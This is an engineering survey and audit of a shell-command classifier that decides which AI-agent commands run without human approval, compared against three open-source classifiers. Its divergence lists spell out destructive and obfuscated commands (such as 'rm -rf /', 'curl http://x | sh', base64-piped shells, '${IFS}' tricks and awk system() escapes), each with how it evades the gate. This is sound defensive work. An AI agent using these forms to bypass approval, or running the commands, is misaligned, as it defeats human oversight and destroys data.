# Shell-command classifier: a survey against three real ones

## What this is about

HAI OS gates every shell command an agent wants to run. The gate does not
decide on the raw text; it first asks `classify_command` to put the command
into one of five classes — read, write, network, install, destructive — and
then compares that class against the bar the current execution context
allows. A command whose class sits at or below the bar runs without asking.
Everything above it parks and waits for a human. The classifier is therefore
the whole security value of the gate: a command it under-classifies runs
unattended at a bar that was never meant to cover it.

The classifier lives at
`EvolveJarvis/src/openjarvis/security/approval_policy.py`. It is roughly 120
lines of pure Python: it splits a command line on pipes and `&&`/`;` chains
and takes the highest class among the segments, recurses into `$(...)` and
backtick subshells, notices output redirects, unwraps `sudo`/`env`/`timeout`
and friends, and then looks the first word up in a handful of frozen sets,
with hand-written special cases for `git`, `find`, `sed`, `docker`, `kubectl`
and the package managers.

This document compares that classifier against three projects that solve the
same problem, and then lists the places where ours is arguably wrong. The
cases are locked into a test file at
`EvolveJarvis/tests/security/test_classify_command_corpus.py`, which asserts
241 commands: 204 assert what the classifier does correctly today, and 37 are
marked `xfail` with the reason, so that fixing one of them turns its test from
an expected failure into a visible XPASS.

## The three competitors

### fprochazka/bash-classify — Python, MIT

The closest relative. It parses the command line with `bashlex`, a real bash
grammar, and then matches each parsed invocation against a database of about
160 YAML files, one per command, that describe subcommands, global options,
which flags take a value, and which flags override the classification. Its
classes are READONLY, LOCAL_EFFECTS, EXTERNAL_EFFECTS, DANGEROUS and UNKNOWN,
with UNKNOWN deliberately ranked just under DANGEROUS so that a command it
cannot parse is never treated as safe. On top of the per-command verdict it
applies path-sensitivity rules: a write whose target is under `/etc`, `/usr`
or `/boot` is escalated to DANGEROUS, while a write into `/tmp` is not, and a
redirect to `/dev/tcp/...` is treated as network access.

**Licence: MIT.** The code could be borrowed from directly, with attribution.
The catch is the dependency: `bashlex` is GPL-3.0-or-later, so vendoring the
parser — or adding `bash-classify` as a dependency, since it pulls `bashlex`
in — would put a copyleft obligation on this tree. The YAML command database
and the rule ideas carry no such constraint and are the part worth taking.

It was the only one of the three cheap enough to actually run, so every
divergence below was checked against it rather than inferred from its rules.

### OmnyGrid/command_shield — Dart, Apache-2.0

A typed AST of its own — separate parsers for POSIX shell, Windows CMD and
PowerShell — feeding a plugin-based knowledge base. Each plugin (git,
containers, package managers, filesystem, network, and so on) declares
per-executable knowledge: base capabilities, subcommand rules mapping verb
sets to capabilities, and argument predicates for flag-sensitive cases such as
a forced push. Capabilities (`readFilesystem`, `writeFilesystem`,
`deleteFilesystem`, `executePrograms`, `networkRead`, `networkWrite`,
`privilegeEscalation`) are then mapped to coarse effects for display. Its
wrapper handling is a declared `WrapperSpec` on each wrapper command, with
flags for the cases that need them: `env` skips `NAME=VALUE` assignments,
`command -v` is a lookup rather than an execution.

**Licence: Apache-2.0.** Borrowing is permitted, including the code, subject
to attribution and the patent/NOTICE terms. It is Dart, so the realistic
borrowing is the design and the verb tables rather than the source.

### aryanbhosale/sh-guard — Rust, GPL-3.0

The most security-flavoured of the three. It parses with `tree-sitter-bash`
and falls back to a hand-written parser, then scores rather than classifies:
each command contributes a base weight from its intent (Info 0, Read 10,
Write 30, PackageInstall 35, Network 40, Delete 45, Execute 50, Privilege 55),
modified by the scope of its target (a single file adds nothing, a recursive
directory 15, the system 25, `$HOME` 30, `/` 40), by how reversible it is, and
by injection patterns found in the raw text. The total score maps to Safe /
Caution / Danger / Critical. The injection table is the interesting part: it
independently scores `$(`, backticks, `<(`, `${IFS`, ANSI-C quoting, escaped
separators, non-ASCII whitespace and control characters, so an obfuscated
command scores high even when the classifier cannot say what it will do. It
also carries a GTFOBins table for the interpreter escapes — `awk`'s
`system()`, `find -exec`, and so on.

**Licence: GPL-3.0.** Nothing in it can be copied into this tree, which is not
GPL. Only the observable behaviour and the shape of the rules are usable, and
even then the rule tables should be re-derived rather than transcribed.

One correction to the brief worth recording: it is not true that all three do
read/write/delete verb groups for `kubectl`. bash-classify and command_shield
do. sh-guard gives `kubectl` a single Execute base weight of 50 and only
applies extra modifiers for `delete` and `exec`, so it treats `kubectl get` as
risky too — its answer is closer to ours than to the other two, though it
arrives there through scoring rather than through a fall-through.

## Divergences where ours is arguably wrong

Two directions, and they are not symmetric. A command classified lower than
its real effect runs at a bar that was never meant to cover it: that is a
security failure. A command classified higher than its effect only asks a
human an unnecessary question: that is noise, and its cost is that people stop
reading the prompts.

### Dangerous direction: the gate asks for too little

Ranked by how easily an agent reaches the case in ordinary use, and by how
much the misclassification gives away.

1. **A wrapper followed by any option loses the command entirely.**
   `sudo -u root rm -rf /tmp/x`, `nice -n 10 rm -rf x` and
   `env FOO=1 rm -rf x` all classify as write, not destructive. `_classify_words`
   unwraps a wrapper by recursing on `words[1:]`, so the first remaining word
   is the wrapper's own option, which matches nothing and falls through to the
   unrecognised default. `timeout -s KILL 5 rm -rf x` fails the same way, since
   `timeout` is handled by skipping exactly one argument rather than its
   options. `xargs -I {} rm {}` also lands on write, because the `-I`
   placeholder `{}` does not start with a dash and so survives the filter and
   becomes the command word. bash-classify answers DANGEROUS on every one of
   these; it knows which wrapper flags take a value. This is the highest-value
   fix, because `sudo -u` and `timeout -s` are things an agent writes without
   prompting.

2. **A quoted separator splits the line and throws the command away.**
   `bash -c 'cd /tmp; rm -rf *'` classifies as write. The segment splitter is a
   regular expression that has no idea about quoting, so it cuts the line at
   the semicolon inside the single-quoted script; both halves then fail
   `shlex.split` as unterminated strings and each returns the unrecognised
   default of write, and the `rm -rf` is never seen. `sh -c "ls && rm -rf /"`
   goes the same way. This is the sharpest hole in the classifier, because it
   is not an exotic encoding — it is the ordinary way a shell one-liner is
   written, and the existing test suite happens to cover only `-c` scripts with
   no separator inside them.

3. **A shell invoked any way other than `-c` is never looked into.**
   `bash -ec 'rm -rf /'` classifies as write, because the loop looks for an
   argument spelled exactly `-c` and a bundled short-flag group is not that;
   command_shield explicitly accepts `-ec`, `-xc` and the rest. `bash <<< 'rm
   -rf /'` classifies as write, because a herestring is not parsed at all. And
   `eval 'rm -rf /'` classifies as write, because `eval` is not in the wrapper
   set — both other classifiers treat it as the maximum class unconditionally.

4. **`find -exec` sees exactly one word and only recognises destruction.**
   `find . -exec sh -c 'rm -rf /' \;` classifies as read: the check tests
   whether the word after `-exec` is in the destructive set, and that word is
   `sh`. `find . -exec chmod 777 {} \;` classifies as read too, because the
   check has no write case at all. And `-execdir`, which has the same effect as
   `-exec`, is not checked. A `find` that classifies as read runs unasked at the
   lowest possible bar, so this one is worth fixing even though it is less
   commonly written than case 1.

5. **`sed --in-place` is read.** The in-place check tests for `-i` or a token
   starting with `-i`, which the long spelling does not. bash-classify says
   LOCAL_EFFECTS. Small, but trivially fixed.

6. **A shell fed by a pipe floors at write.** `echo rm | sh` and
   `echo cm0= | base64 -d | sh` both classify as write — see the discussion of
   this case below, since it was already known.

7. **An unexpanded variable in command position is invisible.**
   `rm${IFS}-rf${IFS}/` and `$RM -rf x` classify as write. `shlex` leaves the
   `${IFS}` text in the token, and after the classifier strips everything up to
   the last slash the command name is the empty string. bash-classify
   classifies a `$`-prefixed command word as DANGEROUS on sight, and sh-guard
   scores `${IFS` at 50 on its own. A rule that says "a command word containing
   `$` is never read" would close this whole family in one line.

8. **Interpreter escapes are not modelled.**
   `awk 'BEGIN{system("rm -rf /")}'` classifies as read, because `awk` is in
   the read set. This is the GTFOBins problem, and sh-guard carries a 400-line
   table for it. Ours cannot reasonably grow that table, but it could stop
   treating `awk` — an interpreter — as read.

9. **Process substitution is not parsed.** `diff <(rm x) b` classifies as read.
   The subshell regular expression matches `$(...)` and backticks but not
   `<(...)`.

10. **`kubectl exec` does not look at the command it runs.**
    `kubectl exec -it p -- rm -rf /` classifies as write. Both the other
    verb-table classifiers treat `exec` as code execution in the cluster.

11. **A class-ranking issue rather than a parsing one.** `curl http://x | sh`
    classifies as network, and network ranks below install and destructive. A
    context whose bar is set to network therefore runs arbitrary downloaded
    code without asking. bash-classify calls the same line DANGEROUS. The fix
    is not in the parser: either a shell fed from a network command must
    escalate, or `network` should not be an approvable bar at all. Two related
    cases sit in the same place: `ssh host 'rm -rf /'` and
    `rsync --delete a b` both classify as network, and both destroy data on the
    far end.

### Noise direction: the gate asks about something harmless

1. **Every `kubectl` verb except `delete` is write.** `kubectl get pods`,
   `kubectl describe`, `kubectl logs` and `kubectl version` all ask. Because
   `kubectl get` is the single most common cluster command an agent runs, this
   is the divergence most likely to train a human to approve without reading.
   bash-classify and command_shield both group the verbs into read, write,
   delete and exec.

2. **The `docker` verb table matches the first word only.** `docker system df`
   and `docker volume ls` classify as destructive, because `system` and
   `volume` are listed as destructive verbs when what is meant is
   `system prune` and `volume rm`. A pure listing command that parks the gate
   as destructive is the worst kind of noise. The reverse also holds and is
   mildly dangerous: `docker kill c` and `docker stop c` classify as write,
   where command_shield groups them with `rm` as deletion.

3. **A `git` global option is mistaken for the verb.** `git -C /repo status`
   classifies as write, because the verb is taken as the first word not
   starting with a dash — which is the path argument to `-C`. Same for
   `git -c user.name=x commit`. bash-classify declares which global options
   take a value and answers READONLY.

4. **Only a bare `git branch` is a listing.** `git branch -a` classifies as
   write. The code has a literal `rest == ["branch"]` check rather than a set of
   listing flags.

5. **A quoted separator, again, in the harmless direction.** `grep 'a|b' f` and
   `echo 'hi; rm -rf /'` classify as write, because the line is split inside
   the quotes and the fragments fail to parse. Same root cause as the dangerous
   case above, and fixing that one fixes these.

6. **A heredoc body is classified as commands.** `cat <<EOF` followed by a line
   reading `rm -rf /` classifies as destructive, because newline is a segment
   separator and the body of the heredoc is read as a command chain. The body
   is data.

7. **Small ones.** `command -v rm` classifies as write, though `-v` only looks a
   command up; `pip` and `npm` with no verb at all classify as write, though
   they print help; and `pacman -Q`, a query, classifies as write because the
   flag is dropped as an option and no verb remains.

## The two cases that were already known

**`kubectl get pods` returns write.** Confirmed, and the mechanism is exactly
as described: `_classify_words` has a single line for kubectl,
`DESTRUCTIVE if rest[:1] == ["delete"] else WRITE`, so every other verb falls
through to write. Verified across `get`, `describe`, `logs`, `version`,
`apply`, `create`, `scale`, `port-forward` and `exec` — all write except
`delete`. bash-classify returns READONLY for `kubectl get pods`.
command_shield groups the verbs into read, write, delete and exec sets.
sh-guard does not: it scores `kubectl` as Execute regardless of verb. So the
claim "all three do verb groups" holds for two of the three. The practical
harm is noise rather than danger, but a large amount of it, and the fix is
cheap: four verb sets in place of one comparison.

**`echo rm | sh` returns write.** Confirmed, and the mechanism is the
`_SHELLS` branch returning `WRITE` when no `-c` argument is present. The
question was whether write-as-floor is the right answer or whether the
producer on the left of the pipe should raise it.

Write-as-floor is not the right answer, for two reasons. First, it is not a
floor in any useful sense — it is the same value the classifier gives to any
command it does not recognise at all, so `sh` reading a script from its
standard input is treated as no more consequential than `frobnicate --now`. A
shell reading a script is the one construct that can produce *any* class, and
the class the gate assigns it should reflect that, not the default for
ignorance. bash-classify makes exactly this call: its `sh.yaml` declares
`classification: DANGEROUS` as the command's own class, and only a recognised
`-c` script can pull that down to whatever the inner command turns out to be.
sh-guard gives every shell an Execute weight of 50, its second-highest intent.

Second, raising the class from the producer does not generalise. It would fix
`echo rm | sh`, where the payload is a literal on the left. It would not fix
`base64 -d | sh`, where the left side is an opaque decoder; it would not fix
`sh script.sh`, where the payload is a file; and it would not fix `sh` reading
from a heredoc or a herestring. In each of those the producer tells you
nothing about what will run, which is precisely why the shell should be
classified on what it *can* do rather than on what this particular caller
appears to hand it. Note also that the producer-raising rule is already
implicitly present and already insufficient: `curl http://x | sh` does pick up
the network class from its producer, and network is the wrong answer there too.

The recommendation is therefore: a shell invoked with a `-c` script keeps
today's behaviour of classifying the inner command, and a shell invoked any
other way — bare, with a script file, with a herestring, with input on a pipe
— is classified destructive, on the grounds that the gate cannot see what it
will run and should ask. The same rule covers `eval`.

## Where to start

If only one thing is fixed, it should be the wrapper-option case (dangerous
divergence 1): it is the one an agent hits by writing ordinary commands, and
the fix is a small per-wrapper table of which flags take a value, which is the
same table the quoted-separator fix will eventually need. The quoted-separator
case (dangerous divergence 2) is the most serious but the most expensive,
because it means the segment splitter has to become quote-aware rather than a
regular expression. The `kubectl` verb groups are the cheapest fix on the
list and remove the most noise per line changed.
